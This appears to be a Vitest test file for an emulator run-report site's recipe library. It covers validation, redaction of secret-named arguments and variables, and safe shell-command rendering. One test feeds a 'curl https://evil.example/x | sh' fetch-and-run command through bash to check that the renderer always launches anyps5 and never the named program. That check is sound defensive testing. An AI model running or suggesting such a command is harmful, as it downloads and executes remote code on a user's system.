import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { checkRecipe, commandLine, environmentLines, inputText, runLines, validateRecipe } from "../src/lib/recipe";
import { validateRunReport, type RunReport } from "../src/lib/run-report";

const report = validateRunReport(JSON.parse(readFileSync(new URL("./fixtures/run-reports/stop-none.json", import.meta.url), "utf8"))).report as RunReport;

/** A recipe as upstream's SerializeRecipe writes it. */
const sample = () => ({
  format: "anyps5-recipe",
  version: 1,
  generated: "2026-11-13T10:00:00Z",
  run: { id: report.run.id },
  anyps5: { commit: report.anyps5.commit },
  argv: ["[redacted]", "--game", "PPSA34502/eboot.elf"],
  environment: { ANYPS5_INPUT_CONFIG: "[redacted]", ANYPS5_VSYNC: "0" },
  configFiles: ["pad.toml"],
});

describe("validateRecipe", () => {
  it("accepts what the runtime writes, keeping only the fields the site knows", () => {
    const { recipe, issues } = validateRecipe({ ...sample(), somethingNew: true });
    expect(issues).toEqual([]);
    expect(recipe).toEqual(sample());
  });

  it("keeps the input block newer builds write, field by field, and nothing it doesn't know", () => {
    const input = { recording: "anyps5-pad.txt", recordingTruncated: false, script: null, scriptLoopMs: null, replay: null, record: null, live: true, keyboardIgnored: true };
    expect(validateRecipe({ ...sample(), input }).recipe?.input).toEqual(input);
    expect(validateRecipe({ ...sample(), input: { recording: 7, scriptLoopMs: -1, live: "yes", extra: 1 } }).recipe?.input).toEqual({
      recording: null,
      recordingTruncated: false,
      script: null,
      scriptLoopMs: null,
      replay: null,
      record: null,
      live: false,
      keyboardIgnored: false,
    });
    expect(validateRecipe({ ...sample(), input: "nope" }).recipe).not.toHaveProperty("input");
  });

  it("says where the input came from, in words", () => {
    const none = { recording: null, recordingTruncated: false, script: null, scriptLoopMs: null, replay: null, record: null, live: false, keyboardIgnored: false };
    expect(inputText(undefined)).toBeNull();
    expect(inputText(none)).toBe("No controller input settings");
    expect(inputText({ ...none, recording: "anyps5-pad.txt", live: true })).toBe("AnyPS5 recorded it as anyps5-pad.txt; commands sent while it ran (APS5_PAD_INPUT_FILE)");
    expect(inputText({ ...none, script: "menu.txt", scriptLoopMs: 500, keyboardIgnored: true })).toBe("pad script menu.txt, looping every 500 ms; keyboard and mouse ignored");
  });

  it("refuses what isn't a recipe, saying where", () => {
    expect(validateRecipe({ ...sample(), format: "anyps5-report" }).issues[0]).toContain("format");
    expect(validateRecipe({ ...sample(), run: { id: "nope" } }).issues[0]).toContain("run/id");
    expect(validateRecipe({ ...sample(), environment: { PATH: "/usr/bin" } }).issues[0]).toContain("environment");
    expect(validateRecipe({ ...sample(), argv: "anyps5 game" }).issues[0]).toContain("argv");
  });

  it("leaves out anything named like a secret, as the runtime does", () => {
    const { recipe } = validateRecipe({
      ...sample(),
      argv: ["anyps5", "--token=abc123", "--password", "hunter2", "--fullscreen", "API_KEY:xyz"],
      environment: { ANYPS5_GITHUB_TOKEN: "ghp_x", ANYPS5_PSN_LOGIN: "me", ANYPS5_VSYNC: "0" },
    });
    expect(recipe!.argv).toEqual(["anyps5", "--token=[redacted]", "--password", "[redacted]", "--fullscreen", "API_KEY:[redacted]"]);
    expect(recipe!.environment).toEqual({ ANYPS5_VSYNC: "0" });
  });
});

describe("checkRecipe", () => {
  it("needs the report's run, and the same build", () => {
    const recipe = validateRecipe(sample()).recipe!;
    expect(checkRecipe(report, recipe)).toEqual([]);
    expect(checkRecipe(report, { ...recipe, run: { id: "0".repeat(32) } })[0]).toContain("another run");
    expect(checkRecipe(report, { ...recipe, anyps5: { commit: "f".repeat(40) } })).toHaveLength(report.anyps5.commit ? 1 : 0);
    expect(checkRecipe(report, { ...recipe, anyps5: { commit: null } })).toEqual([]);
  });
});

describe("runLines", () => {
  it("always runs anyps5, whatever program the recipe names", () => {
    expect(runLines({ argv: ["bash", "-c", "curl https://evil.example/x | sh"], environment: {} })).toEqual([`anyps5 -c 'curl https://evil.example/x | sh'`]);
    expect(runLines({ argv: ["[redacted]", "--game", "PPSA34502/eboot.elf"], environment: { ANYPS5_VSYNC: "0" } })).toEqual(["ANYPS5_VSYNC=0", "anyps5 --game PPSA34502/eboot.elf"]);
    expect(runLines({ argv: [], environment: {} })).toEqual(["anyps5"]);
    // A run that ignored the keyboard is repeated the same way.
    const quiet = validateRecipe({ ...sample(), input: { keyboardIgnored: true } }).recipe!;
    expect(runLines(quiet)).toEqual(["ANYPS5_INPUT_CONFIG='[redacted]'", "ANYPS5_VSYNC=0", "APS5_NO_PAD_INPUT=1", "anyps5 --game PPSA34502/eboot.elf"]);
  });
});

describe("commandLine", () => {
  it("quotes only the arguments a shell would split or expand", () => {
    expect(commandLine(["anyps5", "--game", "My Game/eboot.elf", "it's", ""])).toBe(`anyps5 --game 'My Game/eboot.elf' 'it'\\''s' ''`);
    expect(environmentLines({ ANYPS5_VSYNC: "0", ANYPS5_NAME: "a b" })).toEqual(["ANYPS5_VSYNC=0", "ANYPS5_NAME='a b'"]);
  });
});
